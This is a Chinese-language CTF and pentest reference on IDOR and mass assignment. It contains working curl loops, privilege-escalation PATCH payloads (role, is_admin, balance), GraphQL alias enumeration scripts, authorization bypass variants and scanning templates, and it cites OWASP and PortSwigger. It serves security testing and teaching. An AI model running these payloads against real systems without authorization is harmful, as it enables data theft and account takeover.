---
title: IDOR 与批量赋值
categories: ["web"]
topics: ["IDOR", "越权访问", "批量赋值", "GraphQL node id", "UUID 枚举"]
signals: ["id=", "user_id", "object_id", "is_admin", "role"]
load_when: 出现可预测的资源标识符，或注册/更新接口接受多余字段时
---

# IDOR 与批量赋值

> **适用版本**：通用 Web 框架（Django/DRF、Rails、Spring Boot、Laravel、Express+Prisma、GraphQL 服务端）
> **最后更新**：2026-12-06
> **覆盖**：水平/垂直越权、自增 ID 与 UUID 枚举、GraphQL global id 解码、JSON 嵌套与数组绕过、mass assignment 的字段注入面
> **参考**：OWASP WSTG-ATHZ、PortSwigger Access Control、CWE-639 / CWE-915

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：任何一个「我拿到的对象」与「我身份」之间存在服务端未复查的绑定关系。免费提示——URL 里出现 `/users/42/orders/1187`、`?doc_id=`, JSON 响应里出现 `"owner_id": 7`、JWT payload 里带 `uid/sub` 但路由不校验、GraphQL 返回 `"id": "VXNlcjox"`。

5 分钟命令清单（已登录态，先保存 cookie 到 jar）：

```bash
# 0. 基线：确认自己是 uid=5
curl -s -b jar.txt https://t/api/me | jq .
# 1. 自增 id 邻近替换（先只读，别删）
for i in 1 2 3 4 6 7; do curl -s -o /dev/null -w "$i %{http_code} %{size_download}\n" -b jar.txt https://t/api/users/$i/profile; done
# 2. 嵌套资源：换父级而不是子级
curl -s -b jar.txt https://t/api/users/1/orders | head -c 400
# 3. 批量赋值探测：先 GET 拿到合法 body 再注入
curl -s -b jar.txt https://t/api/users/5 -X PATCH -H 'Content-Type: application/json' -d '{"nickname":"a","role":"admin","is_admin":true,"verified":true,"balance":999999}'
# 4. GraphQL：看 node 接口 id 编解码
curl -s -b jar.txt https://t/graphql -H 'Content-Type: application/json' -d '{"query":"{node(id:\"VXNlcjox\"){...on User{id email role}}}"}'
# 5. UUID 是否可预测：抓 2~3 个对比版本位与时间戳
echo VXNlcjox | base64 -d; echo; echo 'gid://shopify/User/1'
```

| 现象 | 推断 |
| --- | --- |
| 返回 200 且 body 含他人 email/手机号 | 水平越权（读）已成立 |
| 参数从 `id=5` 改 `id=6` 返回 403 但 `id=6&uid=5` 返回 200 | 双参数校验缺陷，污染 `uid` 可控 |
| PATCH 后 GET 显示 `role":"admin"` | mass assignment 生效（已实测） |
| `PUT /users/5` 忽略 `role` 但 `POST /users` 接受 `role` | 注册与更新接口绑定字段集不一致，属典型差异面 |
| GraphQL 返回 `"message":"Not authorized"` 但 `node` 列表泄漏 | 字段级鉴权缺失，需逐字段试 |
| UUID v1 且中间段递增 | 时间可推，可离线生成候选 |
| 401 而非 403 | 可能是 token 作用域问题，换 header/cookie 双投递再试 |

## 核心知识点

### 1. 水平越权（IDOR）的判定本质
服务端必须做「主体-客体绑定校验」：`object.owner_id == session.uid`。漏洞形态不是「参数可控」而是「可控参数决定客体，但绑定校验缺失或被可绕过地实现」。判定顺序：先确认参数确实改变客体（响应内容变化），再确认服务端没校验（换账号复现）。只读探测优先：GET/POST 查询优先于 DELETE，避免破坏赛题状态。

### 2. 标识符可预测性分级
- 自增整数：最易（±1、±1000 批量）。
- 短整型压缩（base64/hex/`gid://`）：先解码再枚举，见下节。
- UUIDv4：理论不可枚举，但常见泄漏源为列表接口、导出接口、邮件预览、GraphQL 报错回显、`Referer`。
- UUIDv1：含时间戳+MAC，可离线生成候选窗口（`uuidgen` 反推或 `python-uuid1` 暴力时间片）。
- 有序 slug / 手机号 / 邮箱：`/invoice/INV-2026-0001` 这类格式枚举成本极低。
- Hashids：需拿到 salt 才可逆；但 salt 常出现在前端 JS bundle。

### 3. GraphQL 的 id 三位一体
Relay 风格 global id = base64(`Type:pk`)。三条独立攻击面：① `node(id:)` 直取任意类型；② `edges.node` 列表无字段级鉴权；③ mutation 参数接受 `userId` 而非从 ctx 取。别名批量（aliases）可在单个请求里枚举上千 id 而绕过按请求计数的限流：

```graphql
{ a0: node(id:"VXNlcjox"){... on User{email}} a1: node(id:"VXNlcjoy"){... on User{email}} }
```

### 4. mass assignment 的双接口差异
框架把请求体整体灌入模型（Rails `params.permit` 漏字段、DRF `fields='__all__'`、Spring `@ModelAttribute` 绑定、Laravel `$fillable` 缺失、Prisma `data: req.body` 直传）。关键差异面：注册接口通常显式挑字段（安全），更新接口常用通用反序列化（危险）。要同时测 `POST /register`、`PATCH /me`、`PUT /users/{id}`、`POST /users/{id}/profile` 四处。

### 5. JSON 嵌套与结构混淆
后端绑定器与鉴权中间件解析的字段路径可能不同：`{"role":"user","profile":{"role":"admin"}}`、`{"roles":["user"],"is_admin":[true]}`、重复键 `{"role":"user","role":"admin"}`（部分解析器取后者，鉴权取前者）。数组与标量互转（`"role":["admin"]`）在强类型语言里可能抛错以外地落库。JSON Patch 风格 `[{"op":"add","path":"/role","value":"admin"}]` 也常被直接应用。

### 6. 越权链的组合价值
单点读越权价值有限，链式才有分：读（拿他人 token/邀请码）→ 写（改他人资料触发密码重置）→ 提权（改自己 role）→ 删除（清理痕迹或触发业务副作用）。CTF 里常见「先 IDOR 读 admin 的 reset_token，再走重置流程拿 admin 会话」，此时 mass assignment 只是备选路径。

## 攻击链与解题流程

### Step 1 建立身份与映射表
**目的**：明确自己是谁、能合法访问哪些客体，形成对照基线。
**命令**：
```bash
curl -s -c jar.txt -X POST https://t/login -d 'u=a&p=a' -o /dev/null
curl -s -b jar.txt https://t/api/me | tee me.json | jq .
```
**前提**：有可用账号；注册开放时先注册两个账号（A、B）做交叉验证。
**失败分支**：注册需邀请码 → 转向 `?ref=`、demo 账号、源码泄漏中的种子数据；登录有验证码 → 见 rate-limit 文档。

### Step 2 定位客体参数并做只读枚举
**目的**：找出「改变该参数即改变客体」的点。
**命令**：用 Step 1 的循环脚本，HTTP 码 + 响应长度双指标；长度聚类（如 1187/1320 字节两簇）比状态码更能揭示存在性。
**前提**：目标未对单 IP 限流，或限流可绕过。
**失败分支**：全部 403 → 试 header 注入 `X-Original-URL`、`X-Rewrite-URL`；全部 200 但内容相同 → 客体不是由该参数决定，找别的参数（body 里的 `docId`、cookie 里的 `tenant`）。

### Step 3 交叉验证绑定校验是否真的缺失
**目的**：排除「服务端其实校验了但返回空数据」的假阳性。
**命令**：A 账号创建资源 R，B 账号读 R；再让 B 读自己的资源对比字段结构。
**前提**：两账号同租户。
**失败分支**：B 读 A 资源返回 404 而非 403 → 可能是软鉴权（先查再判），尝试 mass assignment 改 owner。

### Step 4 写/删越权与字段注入
**目的**：从读升级为写，取得提权或业务副作用。
**命令**：
```bash
curl -s -b jar.txt -X PATCH https://t/api/users/5 -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"email_verified":true}'
curl -s -b jar.txt https://t/api/users/5 | jq '.role'
```
**前提**：更新接口用通用绑定；字段白名单缺失。
**失败分支**：字段被静默丢弃 → 试大小写 `Role`、下划线 `isAdmin`、嵌套 `{"user":{"role":"admin"}}`、JSON Patch、`Content-Type: application/x-www-form-urlencoded` + `role=admin`、XML（若支持）。

### Step 5 链路收口与提权确认
**目的**：把越权结果转化为旗帜或 admin 能力，并留下可复现最小 PoC。
**命令**：按「读他人 token → 重置密码 → 登 admin → 读 flag」串联；每步单独 curl 记录请求响应。
**前提**：重置流程未绑定 session uid。
**失败分支**：重置链接绑定旧 session → 转向直接改自己 role；仍失败则检查是否有第二套 API（`/internal/`、`/v2/`）实现不同鉴权。

## 常见变体与绕过

- **双参数污染**：`?id=6&uid=5`、`?user_id=5&id=6`，服务端校验后者、业务用前者。
- **路径与 body 不一致**：`PATCH /users/5` 但 body `{"id":6,...}`，业务以 body 为准。
- **HTTP 方法切换**：GET 有校验，PUT/PATCH/DELETE 漏校验；或 `GET` → `HEAD`、`POST` → `PUT` 覆盖。
- **批量端点**：`/api/users?ids=1,2,3`、GraphQL aliases、`/export?filter=` 绕过单对象校验。
- **子资源越权**：`/users/5/orders/1187` 只校验 user 5 存在，未校验 order 归属。
- **tenant/org 头注入**：`X-Org-Id: 1`、`?org=1` 切换租户上下文。
- **软删除对象**：`?include_deleted=true` 或 `deleted_at` 字段读回已删数据。
- **字段名混淆提权**：`role` vs `roles` vs `permissions` vs `scope`；数组形式 `["admin"]`；布尔字符串 `"true"`。
- **GraphQL 内省后定向**：`__schema` 找 `Mutation.updateUser(input: UpdateUserInput!)`，看 input 类型是否含 `role/isAdmin`。
- **UUID 泄漏面**：`/api/search`、`/api/feed`、图片 CDN 路径、邮件 HTML 源码、`Error: user 3f2a... not found`。
- **JWT 与 IDOR 叠加**：改 payload `sub` 但签名校验弱（alg=none / 弱密钥），等价于逻辑越权。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.86（支持 `--json`） | 手工探测 |
| ffuf | ≥ 2.1.0 | 数字/UUID 枚举 |
| jq | ≥ 1.6 | 响应字段对比 |
| Burp Suite | ≥ 2024.x（Autorize 扩展） | 自动化越权差分 |
| graphql-cop / graphw00f | latest | GraphQL 鉴权与内省检测 |
| python3 | ≥ 3.11 | 脚本化 |

### 模板 1：IDOR 差分扫描（双账号对照）
```python
#!/usr/bin/env python3
# 对照两个会话同一路径的响应：状态码/长度/关键字段差异即候选越权
import requests, sys, json
A = {"Authorization": "Bearer <tokenA>"}
B = {"Authorization": "Bearer <tokenB>"}
paths = ["/api/users/{}/profile", "/api/users/{}/orders", "/api/docs/{}"]
ids = list(range(1, 21))
for p in paths:
    for i in ids:
        u = "https://target" + p.format(i)
        ra, rb = requests.get(u, headers=A, timeout=8), requests.get(u, headers=B, timeout=8)
        if ra.status_code == 200 and rb.status_code == 200 and ra.text != rb.text:
            same = set(ra.json().keys()) & set(rb.json().keys()) if ra.headers.get("content-type","").startswith("application/json") else set()
            print(f"[DIFF] {u} A={len(ra.text)} B={len(rb.text)} keys={sorted(same)}")
```

### 模板 2：mass assignment 字段字典轰炸
```bash
# 单请求注入多候选字段，观察哪些落库（先 GET 基线，PATCH 后 GET 对比）
FIELDS='{"role":"admin","is_admin":true,"isAdmin":true,"admin":true,"roles":["admin"],"permissions":["*"],"verified":true,"email_verified":true,"balance":999999,"credits":999999,"plan":"enterprise","tier":"admin","status":"active","approved":true}'
curl -s -b jar.txt https://t/api/users/5 > base.json
curl -s -b jar.txt -X PATCH https://t/api/users/5 -H 'Content-Type: application/json' -d "$FIELDS"
curl -s -b jar.txt https://t/api/users/5 > after.json
diff <(jq -S . base.json) <(jq -S . after.json)
```

### 模板 3：GraphQL global id 批量枚举
```python
import base64, requests
def gid(t, i): return base64.b64encode(f"{t}:{i}".encode()).decode()
q = "{" + " ".join(
    f'a{i}: node(id:"{gid("User", i)}"){{... on User{{id email role}}}}' for i in range(1, 51)
) + "}"
r = requests.post("https://target/graphql", json={"query": q}, headers={"Authorization": "Bearer <tok>"})
print(r.text[:2000])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「参数可控」当漏洞 | 改 id 后响应仍是你自己的数据 | 用第二账号交叉读同一客体，内容应属他人 |
| 只测 GET 就下结论 | 报告说存在 IDOR，实际有写校验 | 对写接口重复 Step 3，并检查 PATCH 后落库值 |
| 忽略缓存/LB 差异 | 同一请求偶发 403/200 | 连续 5 次同请求，统计码分布；换 `Cache-Control: no-cache` |
| mass assignment 假阳性 | PATCH 返回 200 但 role 未变 | GET 回读 + 重新登录看会话权限是否变化 |
| UUID 判定过激 | 宣称 UUIDv4 可枚举 | 检查版本位（第 13 位 hex 为 4）与是否 v1 |
| GraphQL 只看 200 | 字段为 null 就认为无数据 | 先别名批量，再对比他人 id 与不存在 id 的错误文本差异（存在性侧信道） |
| 删除操作污染赛题 | 后续步骤全部失效 | 只在副本或确定可重建的资源上做 DELETE 验证 |
| 忽视 403 vs 404 | 误判为「不存在」 | 用确定存在的他人资源对比错误文本长度 |

## 进阶方向

- **字段级鉴权矩阵**：对同一 GraphQL 类型逐字段枚举，构造「谁能读哪些字段」矩阵，常能发现 `User.phone` 与 `User.email` 策略不一致。
- **对象引用图建模**：把 API 视为图（user→order→invoice→file），越权沿最短路径扩散；用 `/api/me` 返回的 id 作为根做 BFS。
- **时序越权（TOCTOU）**：校验后资源 owner 变更（如邀请加入团队瞬间）导致窗口期越权，需并发脚本（见 rate-limit 文档的突刺模板）。
- **反序列化层差异**：同一 body 分别以 JSON 与 form 提交，绑定器行为不同；XML 实体与 YAML 锚点也可能注入额外键。
- **前端隐藏字段回灌**：注册表单里存在 `disabled` 的 `role` 输入，disabled 只影响提交不影响服务端绑定，直接构造请求即可。
- **审计视角的 grep 指纹**：`fields = '__all__'`、`Model.objects.create(**request.data)`、`$request->all()`、`params.permit!`、`BeanUtils.copyProperties(req, entity)`。

## 参考来源

1. OWASP WSTG — Testing for Insecure Direct Object References — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References（访问于 2026-12-06）
2. OWASP WSTG — Testing for Mass Assignment — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/20-Testing_for_Mass_Assignment（访问于 2026-12-06）
3. PortSwigger — Access control vulnerabilities and privilege escalation — https://portswigger.net/web-security/access-control（访问于 2026-12-06）
4. PortSwigger — IDOR labs — https://portswigger.net/web-security/access-control/idor（访问于 2026-12-06）
5. CWE-639 Authorization Bypass Through User-Controlled Key — https://cwe.mitre.org/data/definitions/639.html（访问于 2026-12-06）
6. CWE-915 Improperly Controlled Modification of Dynamically-Determined Object Attributes — https://cwe.mitre.org/data/definitions/915.html（访问于 2026-12-06）
7. GraphQL Relay Global Object Identification Spec — https://relay.dev/graphql/objectidentification.htm（访问于 2026-12-06）
8. HackerOne Hacktivity — IDOR reports — https://hackerone.com/hacktivity?queryString=idor（访问于 2026-12-06）
9. PayloadsAllTheThings — Insecure Direct Object References — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References（访问于 2026-12-06）
